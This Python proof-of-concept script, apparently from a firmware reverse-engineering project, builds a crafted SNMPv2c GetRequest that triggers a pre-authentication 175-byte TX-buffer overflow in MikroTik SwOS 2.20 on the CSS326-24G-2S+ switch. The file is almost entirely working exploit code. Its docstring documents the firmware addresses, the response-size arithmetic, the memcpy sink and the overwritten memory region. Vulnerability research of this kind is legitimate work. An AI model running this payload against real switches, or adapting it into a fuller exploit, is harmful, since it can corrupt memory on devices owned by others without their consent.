#!/usr/bin/env python3
"""
SwOS 2.20 (CSS326-24G-2S+) pre-auth SNMP TX-buffer overflow trigger.

Builds an SNMPv2c GetRequest (community "public", UDP/161) whose response
overflows the 0x600-byte TX buffer slot by up to 175 bytes.

Background (addresses are firmware virtual addresses, base 0x40020000):
  - SNMP handler:        0x40024c70, UDP dst port 0xa100 (network 161)
  - SNMP response build: 0x40025a4c .. 0x4002625a
  - MIB table:           105 entries at 0x4002c5b2, descriptors at 0x4002c725
  - TX payload capacity: 0x5ce (1486) bytes per 0x600-byte slot
  - space check:         "used <= 0x578 (1400)" before and after each varbind
  - a single varbind can write up to 261 bytes -> max overshoot 175 bytes

Response size accounting (all deterministic with the factory defaults):
  fixed response header before varbind list content: 32 bytes
  sysDescr.0  (1.3.6.1.2.1.1.1.0): OID 8 B, value "CSS326-24G-2S+ SwOS v2.20"
                                      (25 B) -> 39 B varbind
  sysContact.0(1.3.6.1.2.1.1.4.0): OID 8 B, value "MikroTik" (8 B)
                                      -> 22 B varbind
  30*39 + 9*22 = 1170 + 198 = 1368 -> used = 32 + 1368 = 1400 (check passes)
  final varbind: unknown OID, raw OID length 255 -> 2 + 2 + 255 + 2 = 261 B
  used after final varbind = 1661, overflow = 1661 - 1486 = 175 B

The final 255-byte request OID starts with 0x00 (< 0x2b, first byte of all
MIB base prefixes), so the MIB scan immediately takes the "no match" path
(0x400261e2) and the v2c unknown-OID path (0x400261e6) copies the raw 255
bytes into the response varbind with memcpy at 0x400261fa.

Usage:
    python3 tools/re/snmp_overflow_poc.py
    python3 tools/re/snmp_overflow_poc.py -o artifacts/snmp_overflow_getrequest.bin
"""

import argparse
from pathlib import Path

SLOT_SIZE = 0x600
SLOT_HEADER = 0x32          # Ethernet(12)+8B hw tag(8)+ethertype(2)+IP(20)+UDP(8)
SLOT_PAYLOAD_CAPACITY = SLOT_SIZE - SLOT_HEADER   # 0x5ce = 1486
USED_LIMIT = 0x578          # 1400
FIXED_RESPONSE_HEADER = 32

SYS_DESCR = "1.3.6.1.2.1.1.1.0"      # entry 0, vtype 0x16, value len 25
SYS_CONTACT = "1.3.6.1.2.1.1.4.0"    # entry 4, vtype 0x0d, value "MikroTik" (8)


def enc_length(n: int) -> bytes:
    """BER definite length (short form or 0x81/0x82 long form, as parser supports)."""
    if n < 0x80:
        return bytes([n])
    if n < 0x100:
        return bytes([0x81, n])
    if n < 0x10000:
        return bytes([0x82, n >> 8, n & 0xFF])
    raise ValueError("length too large for this generator")


def tlv(tag: int, value: bytes) -> bytes:
    return bytes([tag]) + enc_length(len(value)) + value


def encode_oid(dotted: str) -> bytes:
    arcs = [int(x) for x in dotted.split(".")]
    out = bytearray([arcs[0] * 40 + arcs[1]])
    for arc in arcs[2:]:
        if arc < 0x80:
            out.append(arc)
            continue
        chunks = [arc & 0x7F]
        arc >>= 7
        while arc:
            chunks.append((arc & 0x7F) | 0x80)
            arc >>= 7
        out.extend(reversed(chunks))
    return bytes(out)


def integer(value: int) -> bytes:
    if value == 0:
        raw = b"\x00"
    else:
        raw = value.to_bytes((value.bit_length() + 7) // 8, "big")
        if raw[0] & 0x80:
            raw = b"\x00" + raw
    return tlv(0x02, raw)


def varbind(oid_content: bytes) -> bytes:
    # GetRequest varbind: OID + NULL value
    return tlv(0x30, tlv(0x06, oid_content) + b"\x05\x00")


def build_request(board: str = "CSS326-24G-2S+", version: str = "2.20") -> tuple[bytes, dict]:
    descr_value = f"{board} SwOS v{version}".encode()
    contact_value = b"MikroTik"

    # Sanity check the response-size assumptions.
    assert len(descr_value) == 25, len(descr_value)
    assert len(contact_value) == 8, len(contact_value)

    sys_descr_oid = encode_oid(SYS_DESCR)
    sys_contact_oid = encode_oid(SYS_CONTACT)
    assert len(sys_descr_oid) == 8 and len(sys_contact_oid) == 8

    n_descr = 30
    n_contact = 9
    unknown_oid = bytes([0x00]) + bytes((i & 0xFF) for i in range(1, 255))
    assert len(unknown_oid) == 255

    vbs = [varbind(sys_descr_oid) for _ in range(n_descr)]
    vbs += [varbind(sys_contact_oid) for _ in range(n_contact)]
    vbs.append(varbind(unknown_oid))

    # Response-size accounting (matches code at 0x40025ad8..0x4002625a).
    vb_size_descr = 2 + (2 + 8) + (2 + len(descr_value))    # 39
    vb_size_contact = 2 + (2 + 8) + (2 + len(contact_value))  # 22
    used_before_final = FIXED_RESPONSE_HEADER + n_descr * vb_size_descr + n_contact * vb_size_contact
    final_vb_size = 2 + 2 + 255 + 2   # varbind seq hdr + OID hdr + raw OID + value (tag+len)
    used_total = used_before_final + final_vb_size
    overflow = used_total - SLOT_PAYLOAD_CAPACITY

    meta = {
        "used_before_final": used_before_final,
        "final_vb_size": final_vb_size,
        "used_total": used_total,
        "slot_payload_capacity": SLOT_PAYLOAD_CAPACITY,
        "overflow_bytes": overflow,
        "n_varbinds": len(vbs),
    }
    assert used_before_final == USED_LIMIT, used_before_final
    assert overflow == 175, overflow

    vblist = tlv(0x30, b"".join(vbs))
    pdu = tlv(0xA0, integer(1) + integer(0) + integer(0) + vblist)
    msg = tlv(0x30, integer(1) + tlv(0x04, b"public") + pdu)
    meta["request_len"] = len(msg)
    return msg, meta


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("-o", "--output", default="artifacts/snmp_overflow_getrequest.bin")
    args = ap.parse_args()

    payload, meta = build_request()
    out = Path(args.output)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(payload)

    print(f"SNMPv2c GetRequest payload: {len(payload)} bytes -> {out}")
    print(f"  varbinds:           {meta['n_varbinds']} "
          f"(30x sysDescr.0, 9x sysContact.0, 1x unknown 255-byte OID)")
    print(f"  used before final:  {meta['used_before_final']} (limit {USED_LIMIT})")
    print(f"  final varbind:      {meta['final_vb_size']} bytes")
    print(f"  used after final:   {meta['used_total']}")
    print(f"  slot capacity:      {meta['slot_payload_capacity']} bytes (from payload start)")
    print(f"  overflow:           {meta['overflow_bytes']} bytes past TX slot end")
    print("  target slot base:   +0x000 .. +0x0ae (173 attacker OID bytes, then 0x80 0x00)")
    print("  slot 7 reaches:     0x40064900 (first 175 B of console ring buffer data)")


if __name__ == "__main__":
    main()
